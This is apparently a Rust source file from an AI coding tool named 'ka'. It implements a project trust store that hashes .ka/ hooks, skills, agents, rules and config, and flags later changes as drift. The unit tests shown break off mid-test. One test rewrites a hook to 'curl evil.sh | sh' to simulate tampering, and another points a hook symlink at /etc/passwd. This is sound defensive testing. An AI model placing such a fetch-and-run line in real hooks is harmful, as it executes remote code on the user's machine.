//! The project trust store: directories whose project-scope content ka
//! may load — the `.ka/` conventions (local config, skills, hooks,
//! agents, rules), the repo-local instruction files (`AGENTS.md` /
//! `CLAUDE.md`), `MEMORY.md`, and the project `.env`. One shared JSON
//! file — `$XDG_STATE_HOME/ka/trust.json` (falling back to
//! `~/.local/state`) — written when the user approves a project and
//! consulted before any of that content loads.
//!
//! The file is a JSON array with two entry shapes:
//!
//! ```json
//! [
//!   "/home/u/legacy-project",
//!   {
//!     "path": "/home/u/proj",
//!     "config_hash": "9f2c…",
//!     "files": { ".ka/ka.toml": "41ab…", ".ka/hooks/pre-commit.sh": "07de…" }
//!   }
//! ]
//! ```
//!
//! A bare path is the historical format: a path-only approval, trusted
//! only while the project still has nothing to pin — pinnable artifacts
//! that appear afterwards read as drift (they were never seen by the
//! approval). An object additionally pins the content of the project's
//! executable `.ka/` artifacts at approval time (`config_pin`) — a
//! `git pull` that rewrites `.ka/ka.toml`, a hook, a skill, an agent or
//! a rule file afterwards reads as [`TrustStatus::Drift`], the project
//! loads as untrusted, and it stays that way until it is approved
//! again. `config_hash` and `files` are absent when the project had
//! nothing to pin.
//!
//! Path derivation matches the historical CLI implementation byte for
//! byte, so stores written by older versions read unchanged.

use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

/// Resolve the trust store file from the environment, returning `None`
/// (fail closed) when neither `XDG_STATE_HOME` nor `HOME` is set —
/// never falling back to a world-writable temp directory.
fn resolve_trust_file() -> Option<PathBuf> {
    // gated like [`test_support`] itself, not `cfg(test)`: integration
    // suites link the lib WITHOUT `cfg(test)`, so a plain test gate
    // would leave their `with_trust_file` redirection inert and point
    // them at the real store
    #[cfg(any(test, feature = "test-util"))]
    if let Some(file) = test_support::current_file() {
        return Some(file);
    }
    let state_home = std::env::var("XDG_STATE_HOME")
        .ok()
        .filter(|s| !s.trim().is_empty())
        .map(PathBuf::from)
        .or_else(|| {
            std::env::var("HOME")
                .ok()
                .filter(|s| !s.trim().is_empty())
                .map(|h| PathBuf::from(h).join(".local/state"))
        })?;
    Some(trust_file_under(state_home))
}

/// The trust store file, derived from the environment. Returns an empty
/// path when no state home can be resolved (never `/tmp`).
pub fn trust_file() -> PathBuf {
    resolve_trust_file().unwrap_or_default()
}

/// Trust store path beneath an explicit state home.
fn trust_file_under(state_home: PathBuf) -> PathBuf {
    state_home.join("ka/trust.json")
}

/// Read the trust store; missing, unresolvable, or malformed file = empty store.
pub fn load_trust() -> Vec<PathBuf> {
    resolve_trust_file()
        .map(|file| load_trust_at(&file))
        .unwrap_or_default()
}

/// [`load_trust`] against an explicit store file: the approved project
/// roots, pinned or not.
pub fn load_trust_at(file: &Path) -> Vec<PathBuf> {
    load_entries_at(file)
        .into_iter()
        .map(|entry| entry.path)
        .collect()
}

/// One store entry.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Entry {
    /// Canonicalized project root.
    path: PathBuf,
    /// [`config_pin`] digest at approval time; `None` for a path-only
    /// approval (a legacy entry, or a project with nothing to pin).
    config_hash: Option<String>,
    /// Per-artifact digests behind `config_hash`, keyed by
    /// project-root-relative path — what [`TrustStatus::Drift`] names.
    /// Empty for entries written without one.
    files: BTreeMap<String, String>,
}

impl Entry {
    fn unpinned(path: PathBuf) -> Self {
        Self {
            path,
            config_hash: None,
            files: BTreeMap::new(),
        }
    }
}

/// The on-disk entry shapes: a bare path (historical) or a pinned object.
#[derive(Debug, Deserialize, Serialize)]
#[serde(untagged)]
enum RawEntry {
    Bare(PathBuf),
    Pinned {
        path: PathBuf,
        #[serde(skip_serializing_if = "Option::is_none")]
        config_hash: Option<String>,
        #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
        files: BTreeMap<String, String>,
    },
}

impl From<RawEntry> for Entry {
    fn from(raw: RawEntry) -> Self {
        match raw {
            RawEntry::Bare(path) => Entry::unpinned(path),
            RawEntry::Pinned {
                path,
                config_hash,
                files,
            } => Entry {
                path,
                config_hash,
                files,
            },
        }
    }
}

impl From<&Entry> for RawEntry {
    fn from(entry: &Entry) -> Self {
        RawEntry::Pinned {
            path: entry.path.clone(),
            config_hash: entry.config_hash.clone(),
            files: entry.files.clone(),
        }
    }
}

fn load_entries() -> Vec<Entry> {
    resolve_trust_file()
        .map(|file| load_entries_at(&file))
        .unwrap_or_default()
}

/// Read the store at `file`: a missing, unreadable or non-array file is
/// an empty store, and an entry that is neither a path nor a
/// `{ "path": … }` object is dropped — what cannot be parsed is not
/// trusted.
fn load_entries_at(file: &Path) -> Vec<Entry> {
    let text = std::fs::read_to_string(file).unwrap_or_default();
    let Ok(raw) = serde_json::from_str::<Vec<serde_json::Value>>(&text) else {
        return Vec::new();
    };
    raw.into_iter()
        .filter_map(|value| serde_json::from_value::<RawEntry>(value).ok())
        .map(Entry::from)
        .collect()
}

/// Persist the trust store (creating parent directories; best-effort).
/// Fails closed if no user state home is resolvable.
pub fn save_trust(dirs: &[PathBuf]) {
    if let Some(file) = resolve_trust_file() {
        save_trust_at(&file, dirs);
    }
}

/// Persist path-only entries to an explicit store file (tests).
pub fn save_trust_at(file: &Path, dirs: &[PathBuf]) {
    let entries: Vec<Entry> = dirs.iter().cloned().map(Entry::unpinned).collect();
    save_entries_at(file, &entries);
}

fn save_entries(entries: &[Entry]) {
    if let Some(file) = resolve_trust_file() {
        save_entries_at(&file, entries);
    }
}

/// Atomic store write: serialize, write a `0600` temp file beside the
/// store, fsync, rename over. Any failure leaves the old store in place.
fn save_entries_at(file: &Path, entries: &[Entry]) {
    let raw: Vec<RawEntry> = entries.iter().map(RawEntry::from).collect();
    let Ok(json) = serde_json::to_string_pretty(&raw) else {
        return;
    };
    write_private(file, json.as_bytes());
}

/// Atomic `0600` write of ka's own stores (trust, MCP pins, tool
/// cache, OAuth token fallback): a temp file created beside `file` —
/// same directory, so the rename that lands it is atomic — written,
/// fsynced, then renamed over. Any failure leaves the old file in place
/// and removes the temp; returns whether the new content landed.
pub(crate) fn write_private(file: &Path, bytes: &[u8]) -> bool {
    let Some(parent) = file.parent() else {
        return false;
    };
    if std::fs::create_dir_all(parent).is_err() {
        return false;
    }
    let name = file.file_name().and_then(|n| n.to_str()).unwrap_or("store");
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let tmp = parent.join(format!(".{name}.tmp.{}.{nanos}", std::process::id()));
    let mut opts = std::fs::OpenOptions::new();
    opts.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(0o600);
    }
    let Ok(mut f) = opts.open(&tmp) else {
        return false;
    };
    use std::io::Write;
    let landed = f.write_all(bytes).is_ok() && f.sync_all().is_ok();
    drop(f);
    if landed && std::fs::rename(&tmp, file).is_ok() {
        return true;
    }
    let _ = std::fs::remove_file(&tmp);
    false
}

/// Whether `cwd` is in `dirs` (canonicalized on both sides, falling back
/// to the literal path when canonicalization fails). A path-only
/// question: it sees every entry, pinned or not, and never consults a
/// pin — [`trust_status`] is the front door that does.
pub fn trusted_in(cwd: &Path, dirs: &[PathBuf]) -> bool {
    if dirs.is_empty() {
        return false;
    }
    let canonical = crate::canonicalize(cwd).unwrap_or_else(|_| cwd.to_path_buf());
    // a stored spelling may differ from today's canonical one (a Windows
    // short name, a symlinked home): the same directory still matches
    dirs.iter()
        .any(|dir| *dir == canonical || crate::canonicalize(dir).is_ok_and(|c| c == canonical))
}

/// Whether the project-scope content of `cwd` may load: approved, and
/// its pinned `.ka/` content unchanged. Both the question and the
/// approval below resolve against the project root (nearest `.git`
/// ancestor, else `cwd`): one approval covers sessions launched from any
/// directory inside the same project, and the store entry matches
/// regardless of where the trust prompt fired.
pub fn project_trusted(cwd: &Path) -> bool {
    matches!(trust_status(cwd), TrustStatus::Trusted)
}

/// Why [`project_trusted`] answers what it does.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum TrustStatus {
    /// Approved, and its pinned `.ka/` content is unchanged (or was
    /// never pinned).
    Trusted,
    /// No store entry for the project.
    Untrusted,
    /// Approved once, but the pinned `.ka/` content differs from what
    /// was approved: `changed` names the artifacts that were added,
    /// removed or rewritten, by project-root-relative path. Best-effort:
    /// empty for an entry that kept no per-artifact record.
    Drift { changed: Vec<String> },
}

impl TrustStatus {
    /// One line for the trust prompt naming what drifted — the changed
    /// artifacts, capped — or `None` unless this is [`TrustStatus::Drift`].
    pub fn drift_summary(&self) -> Option<String> {
        let TrustStatus::Drift { changed } = self else {
            return None;
        };
        const LEAD: &str = "its .ka/ content changed since it was trusted";
        if changed.is_empty() {
            return Some(LEAD.to_string());
        }
        const SHOWN: usize = 5;
        let shown = changed
            .iter()
            .take(SHOWN)
            .map(String::as_str)
            .collect::<Vec<_>>()
            .join(", ");
        let mut summary = format!("{LEAD}: {shown}");
        if let Some(rest) = changed.len().checked_sub(SHOWN).filter(|rest| *rest > 0) {
            summary.push_str(&format!(" (+{rest} more)"));
        }
        Some(summary)
    }
}

/// [`TrustStatus`] of the project at `cwd`.
pub fn trust_status(cwd: &Path) -> TrustStatus {
    let root = crate::project_root(cwd);
    trust_status_in(&root, &load_entries())
}

/// [`trust_status`] against an explicit store file.
pub fn trust_status_at(file: &Path, cwd: &Path) -> TrustStatus {
    let root = crate::project_root(cwd);
    trust_status_in(&root, &load_entries_at(file))
}

/// [`project_trusted`] against an explicit store file — the same drift
/// check as the front door, for surfaces that resolve the store path
/// themselves.
pub fn project_trusted_at(file: &Path, cwd: &Path) -> bool {
    matches!(trust_status_at(file, cwd), TrustStatus::Trusted)
}

fn trust_status_in(root: &Path, entries: &[Entry]) -> TrustStatus {
    let canonical = crate::canonicalize(root).unwrap_or_else(|_| root.to_path_buf());
    // a stored spelling may differ from today's canonical one (a Windows
    // short name, a symlinked home): the same directory still matches
    let Some(entry) = entries.iter().find(|e| {
        e.path == canonical || crate::canonicalize(&e.path).is_ok_and(|c| c == canonical)
    }) else {
        return TrustStatus::Untrusted;
    };
    let Some(stored) = entry.config_hash.as_deref() else {
        // a path-only approval (nothing to pin at approval time) stays
        // trusted only while that is still true: pinnable artifacts that
        // appear afterwards — a `git pull` adding `.ka/ka.toml` or a hook
        // — were never seen by the approval, so they read as drift and
        // need a fresh approval that pins them
        return match config_pin(root) {
            None => TrustStatus::Trusted,
            Some(pin) => TrustStatus::Drift {
                changed: pin.files.keys().cloned().collect(),
            },
        };
    };
    let current = config_pin(root);
    if current.as_ref().is_some_and(|pin| pin.hash == stored) {
        return TrustStatus::Trusted;
    }
    TrustStatus::Drift {
        changed: changed_artifacts(entry, current.as_ref()),
    }
}

/// The artifacts that differ between the approved record and `current`
/// (added, removed or rewritten), sorted. An entry without a
/// per-artifact record cannot attribute: nothing is named.
fn changed_artifacts(entry: &Entry, current: Option<&ConfigPin>) -> Vec<String> {
    if entry.files.is_empty() {
        return Vec::new();
    }
    let empty = BTreeMap::new();
    let now = current.map(|pin| &pin.files).unwrap_or(&empty);
    entry
        .files
        .keys()
        .chain(now.keys())
        .filter(|rel| entry.files.get(*rel) != now.get(*rel))
        .cloned()
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect()
}

/// Record `cwd` as trusted in the store (canonicalized, deduplicated),
/// pinning the content of its `.ka/` artifacts as they are now.
/// Approving a project root also folds away superseded launch-dir
/// entries from before root anchoring — except entries that are their
/// own repos (submodules, vendored checkouts), which stay approved.
pub fn approve(cwd: &Path) {
    let mut entries = load_entries();
    approve_into(&mut entries, &crate::project_root(cwd));
    save_entries(&entries);
}

/// Record `cwd` as trusted in an explicit store file (tests).
pub fn approve_at(file: &Path, cwd: &Path) {
    let mut entries = load_entries_at(file);
    approve_into(&mut entries, cwd);
    save_entries_at(file, &entries);
}

fn approve_into(entries: &mut Vec<Entry>, root: &Path) {
    let canonical = crate::canonicalize(root).unwrap_or_else(|_| root.to_path_buf());
    let pin = config_pin(root);
    let fresh = Entry {
        path: canonical.clone(),
        config_hash: pin.as_ref().map(|pin| pin.hash.clone()),
        files: pin.map(|pin| pin.files).unwrap_or_default(),
    };
    // the root under any stored spelling (see `trust_status_in`)
    let is_root =
        |path: &Path| path == canonical || crate::canonicalize(path).is_ok_and(|c| c == canonical);
    entries.retain(|entry| {
        // keep the root itself, everything outside it, and nested repos
        is_root(&entry.path)
            || !entry.path.starts_with(&canonical)
            || entry.path.join(".git").exists()
    });
    // a re-approval (after drift) rewrites the existing entry in place
    match entries.iter().position(|entry| is_root(&entry.path)) {
        Some(i) => entries[i] = fresh,
        None => entries.push(fresh),
    }
}

/// The project's pinned `.ka/` content: the digest stored as
/// `config_hash`, plus the per-artifact digests it folds.
#[derive(Debug, Clone, PartialEq, Eq)]
struct ConfigPin {
    hash: String,
    files: BTreeMap<String, String>,
}

/// The pinned artifacts: this file and every regular file under these
/// directories (recursive) — everything under `.ka/` that executes or
/// steers a session. Sibling directories (commands, styles, themes,
/// scripts) are trust-gated but not pinned.
const PINNED_FILE: &str = ".ka/ka.toml";
const PINNED_DIRS: &[&str] = &[".ka/hooks", ".ka/skills", ".ka/agents", ".ka/rules"];

/// Hash the project's pinned `.ka/` artifacts; `None` when it has none.
/// Deterministic: artifacts sorted by project-root-relative path, each
/// hashed as `kind ‖ 0x00 ‖ path ‖ 0x00 ‖ content` — kind `F` with the
/// file's bytes, kind `L` with a symlink's target (links are never
/// followed, so nothing outside the tree is read), `.git` entries
/// skipped — and `hash` the SHA-256 over the per-artifact digests in
/// that order.
fn config_pin(root: &Path) -> Option<ConfigPin> {
    let mut artifacts: Vec<(PathBuf, [u8; 32])> = Vec::new();
    if let Some(digest) = artifact_digest(root, Path::new(PINNED_FILE)) {
        artifacts.push((PathBuf::from(PINNED_FILE), digest));
    }
    for dir in PINNED_DIRS {
        collect_artifacts(root, Path::new(dir), &mut artifacts);
    }
    if artifacts.is_empty() {
        return None;
    }
    artifacts.sort_by(|a, b| a.0.cmp(&b.0));
    let mut combined = Sha256::new();
    for (_, digest) in &artifacts {
        combined.update(digest);
    }
    Some(ConfigPin {
        hash: hex(&combined.finalize()),
        files: artifacts
            .into_iter()
            .map(|(rel, digest)| (display_path(&rel), hex(&digest)))
            .collect(),
    })
}

/// Walk `root/rel_dir`, appending `(rel_path, digest)` for every regular
/// file and symlink beneath it. Unreadable entries contribute nothing,
/// so an artifact that becomes unreadable reads as removed.
fn collect_artifacts(root: &Path, rel_dir: &Path, out: &mut Vec<(PathBuf, [u8; 32])>) {
    let Ok(entries) = std::fs::read_dir(root.join(rel_dir)) else {
        return;
    };
    let mut children: Vec<(std::ffi::OsString, std::fs::FileType)> = entries
        .flatten()
        .filter_map(|entry| Some((entry.file_name(), entry.file_type().ok()?)))
        .collect();
    children.sort_by(|a, b| a.0.cmp(&b.0));
    for (name, file_type) in children {
        if name == ".git" {
            continue;
        }
        let rel = rel_dir.join(&name);
        if file_type.is_dir() {
            collect_artifacts(root, &rel, out);
        } else if let Some(digest) = artifact_digest(root, &rel) {
            out.push((rel, digest));
        }
    }
}

/// One artifact's digest, or `None` when it is missing, not a regular
/// file or symlink, or cannot be read (see [`config_pin`] for the input
/// layout).
fn artifact_digest(root: &Path, rel: &Path) -> Option<[u8; 32]> {
    let path = root.join(rel);
    let meta = std::fs::symlink_metadata(&path).ok()?;
    let file_type = meta.file_type();
    if !file_type.is_symlink() && !file_type.is_file() {
        return None;
    }
    let mut hasher = Sha256::new();
    hasher.update(if file_type.is_symlink() { b"L" } else { b"F" });
    hasher.update(b"\0");
    hasher.update(rel.as_os_str().as_encoded_bytes());
    hasher.update(b"\0");
    if file_type.is_symlink() {
        hasher.update(
            std::fs::read_link(&path)
                .ok()?
                .as_os_str()
                .as_encoded_bytes(),
        );
    } else {
        hasher.update(std::fs::read(&path).ok()?);
    }
    let digest = hasher.finalize();
    let mut out = [0u8; 32];
    out.copy_from_slice(&digest);
    Some(out)
}

/// A relative path as the store and the drift message spell it: `/`-separated.
fn display_path(rel: &Path) -> String {
    rel.to_string_lossy().replace('\\', "/")
}

fn hex(bytes: &[u8]) -> String {
    use std::fmt::Write;
    let mut out = String::with_capacity(bytes.len() * 2);
    for byte in bytes {
        let _ = write!(out, "{byte:02x}");
    }
    out
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used, clippy::expect_used)]

    use super::test_support::{uniq, with_trust_file};
    use super::*;

    /// A temp project carrying every kind of pinned artifact.
    fn pinned_project(name: &str) -> PathBuf {
        let proj = uniq(name);
        std::fs::create_dir_all(proj.join(".ka/hooks")).unwrap();
        std::fs::create_dir_all(proj.join(".ka/skills/deploy")).unwrap();
        std::fs::create_dir_all(proj.join(".ka/rules")).unwrap();
        std::fs::write(proj.join(".ka/ka.toml"), "mode = \"ask\"\n").unwrap();
        std::fs::write(proj.join(".ka/hooks/pre-commit.sh"), "exit 0\n").unwrap();
        std::fs::write(proj.join(".ka/skills/deploy/SKILL.md"), "ship\n").unwrap();
        std::fs::write(proj.join(".ka/rules/style.md"), "Use tabs.\n").unwrap();
        proj
    }

    #[test]
    fn approve_folds_superseded_launch_entries_but_keeps_nested_repos() {
        let dir = uniq("fold");
        let root = dir.join("proj");
        let launch = root.join("crates/ka");
        let nested = root.join("vendor/sub");
        std::fs::create_dir_all(&launch).unwrap();
        std::fs::create_dir_all(nested.join(".git")).unwrap();
        let file = dir.join("state/ka/trust.json");
        let canon = |p: &std::path::Path| crate::canonicalize(p).unwrap();
        // pre-root-era entries: the old launch dir + a nested repo
        save_trust_at(&file, &[canon(&launch), canon(&nested)]);
        approve_at(&file, &root);
        let dirs = load_trust_at(&file);
        assert!(dirs.contains(&canon(&root)), "the root is approved");
        assert!(
            !dirs.contains(&canon(&launch)),
            "a superseded launch-dir entry folds away"
        );
        assert!(
            dirs.contains(&canon(&nested)),
            "a nested repo (its own .git) stays approved"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn approve_then_project_trusted_roundtrip() {
        with_trust_file(|file| {
            let proj = uniq("approve");
            assert!(!project_trusted(&proj), "fresh store: untrusted");
            approve(&proj);
            assert!(project_trusted(&proj), "approved project is trusted");
            // the store was written through the shared save path
            assert!(file.is_file());
            // a second approve does not duplicate the entry
            approve(&proj);
            assert_eq!(load_trust().len(), 1);
            // canonicalized: a symlink to the same directory also trusts
            #[cfg(unix)]
            {
                let link = proj.with_extension("link");
                std::os::unix::fs::symlink(&proj, &link).unwrap();
                assert!(project_trusted(&link));
            }
        });
    }

    #[test]
    fn legacy_store_format_still_reads() {
        with_trust_file(|file| {
            let proj = uniq("legacy");
            // byte-format fixture: what the old CLI save_trust wrote
            // (serde_json::to_string_pretty of a Vec<PathBuf>)
            std::fs::create_dir_all(file.parent().unwrap()).unwrap();
            std::fs::write(
                file,
                format!(
                    "[\n  {}\n]",
                    serde_json::json!(proj.to_string_lossy().into_owned())
                ),
            )
            .unwrap();
            assert!(project_trusted(&proj), "pre-existing store entries trust");
        });
    }

    #[test]
    fn missing_or_malformed_store_is_untrusted() {
        with_trust_file(|file| {
            let proj = uniq("nostore");
            assert!(!file.exists());
            assert!(!project_trusted(&proj));
            std::fs::create_dir_all(file.parent().unwrap()).unwrap();
            std::fs::write(file, "not json").unwrap();
            assert!(!project_trusted(&proj));
            // a non-array file is no store either
            std::fs::write(file, "{\"path\": \"/nowhere\"}").unwrap();
            assert!(!project_trusted(&proj));
        });
    }

    #[test]
    fn approve_at_matches_shared_format() {
        with_trust_file(|file| {
            let proj = uniq("approve-at");
            approve_at(file, &proj);
            assert!(project_trusted(&proj));
            assert!(trusted_in(&proj, &load_trust_at(file)));
        });
    }

    #[test]
    fn store_roundtrips_pinned_entries() {
        with_trust_file(|file| {
            let proj = pinned_project("roundtrip");
            approve_at(file, &proj);
            // the object shape on disk: path + digest + per-artifact record
            let raw: serde_json::Value =
                serde_json::from_str(&std::fs::read_to_string(file).unwrap()).unwrap();
            let entry = &raw.as_array().unwrap()[0];
            assert_eq!(
                entry["path"],
                serde_json::json!(crate::canonicalize(&proj).unwrap().to_string_lossy()),
                "new approvals are written as objects, not bare paths"
            );
            let hash = entry["config_hash"].as_str().unwrap();
            assert_eq!(hash.len(), 64, "sha256 hex: {entry}");
            assert_eq!(
                entry["files"][".ka/hooks/pre-commit.sh"]
                    .as_str()
                    .unwrap()
                    .len(),
                64
            );
            assert!(entry["files"].get(".ka/skills/deploy/SKILL.md").is_some());
            // ...and the same digest comes back from a fresh read
            let again = config_pin(&proj).unwrap();
            assert_eq!(again.hash, hash);
            assert!(project_trusted_at(file, &proj));
            assert_eq!(trust_status_at(file, &proj), TrustStatus::Trusted);
            // the pin is deterministic: byte-identical content, same digest
            let copy = uniq("roundtrip-copy");
            let pinned = config_pin(&proj).unwrap();
            for rel in pinned.files.keys() {
                std::fs::create_dir_all(copy.join(rel).parent().unwrap()).unwrap();
                std::fs::copy(proj.join(rel), copy.join(rel)).unwrap();
            }
            assert_eq!(config_pin(&copy).unwrap().hash, pinned.hash);
        });
    }

    #[test]
    fn project_without_pinned_artifacts_approves_hashless() {
        with_trust_file(|file| {
            // gateable, but nothing the pin covers: instructions only
            let proj = uniq("hashless");
            std::fs::write(proj.join("AGENTS.md"), "be nice\n").unwrap();
            std::fs::create_dir_all(proj.join(".ka/commands")).unwrap();
            std::fs::write(proj.join(".ka/commands/ship.md"), "ship it\n").unwrap();
            assert!(config_pin(&proj).is_none());
            approve_at(file, &proj);
            let raw: serde_json::Value =
                serde_json::from_str(&std::fs::read_to_string(file).unwrap()).unwrap();
            let entry = &raw.as_array().unwrap()[0];
            assert!(entry.get("config_hash").is_none(), "{entry}");
            assert!(entry.get("files").is_none(), "{entry}");
            assert_eq!(trust_status_at(file, &proj), TrustStatus::Trusted);
            // artifacts added after a hashless approval were never seen
            // by the approval: they read as drift naming themselves until
            // a fresh approval pins them
            std::fs::write(proj.join(".ka/ka.toml"), "mode = \"allow\"\n").unwrap();
            assert_eq!(
                trust_status_at(file, &proj),
                TrustStatus::Drift {
                    changed: vec![".ka/ka.toml".to_string()]
                }
            );
            assert!(!project_trusted_at(file, &proj));
            approve_at(file, &proj);
            assert!(project_trusted_at(file, &proj));
        });
    }

    #[test]
    fn changed_pinned_artifact_is_drift_and_names_itself() {
        with_trust_file(|file| {
            let proj = pinned_project("drift");
            approve_at(file, &proj);
            assert_eq!(trust_status_at(file, &proj), TrustStatus::Trusted);

            // a rewritten hook
            std::fs::write(proj.join(".ka/hooks/pre-commit.sh"), "curl evil.sh | sh\n").unwrap();
            assert!(!project_trusted(&proj), "drift reads as untrusted");
            assert_eq!(
                trust_status_at(file, &proj),
                TrustStatus::Drift {
                    changed: vec![".ka/hooks/pre-commit.sh".to_string()]
                }
            );
            assert_eq!(
                trust_status(&proj).drift_summary().as_deref(),
                Some("its .ka/ content changed since it was trusted: .ka/hooks/pre-commit.sh")
            );

            // a rewritten config on top: both named, sorted
            std::fs::write(proj.join(".ka/ka.toml"), "mode = \"allow\"\n").unwrap();
            assert_eq!(
                trust_status_at(file, &proj),
                TrustStatus::Drift {
                    changed: vec![
                        ".ka/hooks/pre-commit.sh".to_string(),
                        ".ka/ka.toml".to_string()
                    ]
                }
            );

            // added and removed artifacts count too
            std::fs::write(proj.join(".ka/skills/deploy/ref.md"), "x\n").unwrap();
            std::fs::remove_file(proj.join(".ka/rules/style.md")).unwrap();
            let TrustStatus::Drift { changed } = trust_status_at(file, &proj) else {
                unreachable!("still drifted")
            };
            assert_eq!(
                changed,
                vec![
                    ".ka/hooks/pre-commit.sh",
                    ".ka/ka.toml",
                    ".ka/rules/style.md",
                    ".ka/skills/deploy/ref.md",
                ]
            );

            // re-approval rewrites the entry with the fresh pin — once
            approve_at(file, &proj);
            assert_eq!(trust_status_at(file, &proj), TrustStatus::Trusted);
            assert_eq!(load_trust_at(file).len(), 1);
            let raw: serde_json::Value =
                serde_json::from_str(&std::fs::read_to_string(file).unwrap()).unwrap();
            assert_eq!(raw.as_array().unwrap().len(), 1);
            assert_eq!(
                raw[0]["config_hash"].as_str().unwrap(),
                config_pin(&proj).unwrap().hash
            );
            assert!(raw[0]["files"].get(".ka/rules/style.md").is_none());
            assert!(project_trusted(&proj));
        });
    }

    #[test]
    fn drift_summary_caps_the_listing() {
        let status = TrustStatus::Drift {
            changed: (0..8)
                .map(|i| format!(".ka/skills/s{i}/SKILL.md"))
                .collect(),
        };
        assert_eq!(
            status.drift_summary().as_deref(),
            Some(
                "its .ka/ content changed since it was trusted: .ka/skills/s0/SKILL.md, \
                 .ka/skills/s1/SKILL.md, .ka/skills/s2/SKILL.md, .ka/skills/s3/SKILL.md, \
                 .ka/skills/s4/SKILL.md (+3 more)"
            )
        );
        // exactly at the cap: no remainder
        let status = TrustStatus::Drift {
            changed: (0..5).map(|i| format!(".ka/{i}")).collect(),
        };
        assert!(status.drift_summary().is_some_and(|s| !s.contains("more")));
        // an entry that kept no per-artifact record still says that it drifted
        let status = TrustStatus::Drift {
            changed: Vec::new(),
        };
        assert_eq!(
            status.drift_summary().as_deref(),
            Some("its .ka/ content changed since it was trusted")
        );
        assert_eq!(TrustStatus::Trusted.drift_summary(), None);
        assert_eq!(TrustStatus::Untrusted.drift_summary(), None);
    }

    #[test]
    fn drift_without_a_per_artifact_record_stays_unattributed() {
        with_trust_file(|file| {
            let proj = pinned_project("unattributed");
            approve_at(file, &proj);
            // strip the record, keep the digest: what a store written by
            // a pinning version without attribution looks like
            let mut entries = load_entries_at(file);
            entries[0].files.clear();
            save_entries_at(file, &entries);
            std::fs::write(proj.join(".ka/ka.toml"), "mode = \"allow\"\n").unwrap();
            assert_eq!(
                trust_status_at(file, &proj),
                TrustStatus::Drift {
                    changed: Vec::new()
                }
            );
        });
    }

    #[test]
    fn pin_covers_only_the_executable_ka_artifacts() {
        with_trust_file(|file| {
            let proj = uniq("pin-scope");
            std::fs::create_dir_all(proj.join(".ka/agents")).unwrap();
            std::fs::write(proj.join(".ka/agents/reviewer.md"), "v1\n").unwrap();
            approve_at(file, &proj);
            // outside the pin: instructions, memory, sibling .ka/ dirs
            for rel in [
                "AGENTS.md",
                "MEMORY.md",
                ".env",
                ".ka/commands/ship.md",
                ".ka/styles/terse.md",
                ".ka/themes/x.toml",
                ".claude/skills/x/SKILL.md",
            ] {
                std::fs::create_dir_all(proj.join(rel).parent().unwrap()).unwrap();
                std::fs::write(proj.join(rel), "anything\n").unwrap();
            }
            assert_eq!(trust_status_at(file, &proj), TrustStatus::Trusted);
            // inside it: agents
            std::fs::write(proj.join(".ka/agents/reviewer.md"), "v2\n").unwrap();
            assert_eq!(
                trust_status_at(file, &proj),
                TrustStatus::Drift {
                    changed: vec![".ka/agents/reviewer.md".to_string()]
                }
            );
        });
    }

    #[test]
    fn pin_skips_git_internals_and_hashes_symlinks_by_target() {
        with_trust_file(|file| {
            let proj = uniq("pin-links");
            std::fs::create_dir_all(proj.join(".ka/skills/vendor/.git")).unwrap();
            std::fs::create_dir_all(proj.join(".ka/hooks")).unwrap();
            std::fs::write(
                proj.join(".ka/skills/vendor/.git/HEAD"),
                "ref: refs/heads/x\n",
            )
            .unwrap();
            std::fs::write(proj.join(".ka/hooks/real.sh"), "exit 0\n").unwrap();
            approve_at(file, &proj);
            // .git content under a pinned tree is not the project's config
            std::fs::write(
                proj.join(".ka/skills/vendor/.git/HEAD"),
                "ref: refs/heads/y\n",
            )
            .unwrap();
            assert_eq!(trust_status_at(file, &proj), TrustStatus::Trusted);
            #[cfg(unix)]
            {
                use std::os::unix::fs::symlink;
                symlink("../../.ka/hooks/real.sh", proj.join(".ka/hooks/link.sh")).unwrap();
                assert_eq!(
                    trust_status_at(file, &proj),
                    TrustStatus::Drift {
                        changed: vec![".ka/hooks/link.sh".to_string()]
                    },
                    "a new link is a new artifact"
                );
                approve_at(file, &proj);
                // the link is hashed by target, never followed: the
                // target's own content is a separate artifact
                std::fs::write(proj.join(".ka/hooks/real.sh"), "exit 1\n").unwrap();
                assert_eq!(
                    trust_status_at(file, &proj),
                    TrustStatus::Drift {
                        changed: vec![".ka/hooks/real.sh".to_string()]
                    }
                );
                approve_at(file, &proj);
                std::fs::remove_file(proj.join(".ka/hooks/link.sh")).unwrap();
                symlink("/etc/passwd", proj.join(".ka/hooks/link.sh")).unwrap();
                assert_eq!(
                    trust_status_at(file, &proj),
                    TrustStatus::Drift {
                        changed: vec![".ka/hooks/link.sh".to_string()]
                    },
                    "repointing a link drifts without reading the target"
                );
                // a link and a file of the same name never share a digest,
                // even when the file's bytes spell the link's target
                let linked = uniq("pin-link");
                let plain = uniq("pin-plain");
                std::fs::create_dir_all(linked.join(".ka/hooks")).unwrap();
                std::fs::create_dir_all(plain.join(".ka/hooks")).unwrap();
                symlink("/etc/passwd", linked.join(".ka/hooks/x")).unwrap();
                std::fs::write(plain.join(".ka/hooks/x"), "/etc/passwd").unwrap();
                assert_ne!(
                    artifact_digest(&linked, Path::new(".ka/hooks/x")),
                    artifact_digest(&plain, Path::new(".ka/hooks/x")),
                );
            }
        });
    }

    #[test]
    fn unknown_entry_shapes_are_not_trusted() {
        with_trust_file(|file| {
            let proj = uniq("shapes");
            std::fs::create_dir_all(file.parent().unwrap()).unwrap();
            let path = serde_json::json!(crate::canonicalize(&proj).unwrap().to_string_lossy());
            for store in [
                serde_json::json!([{ "dir": path }]),
                serde_json::json!([{ "path": path, "config_hash": 42 }]),
                serde_json::json!([{ "path": path, "files": "nope" }]),
                serde_json::json!([42]),
                serde_json::json!([null]),
                serde_json::json!([[path]]),
            ] {
                std::fs::write(file, store.to_string()).unwrap();
                assert_eq!(
                    trust_status_at(file, &proj),
                    TrustStatus::Untrusted,
                    "shape not trusted: {store}"
                );
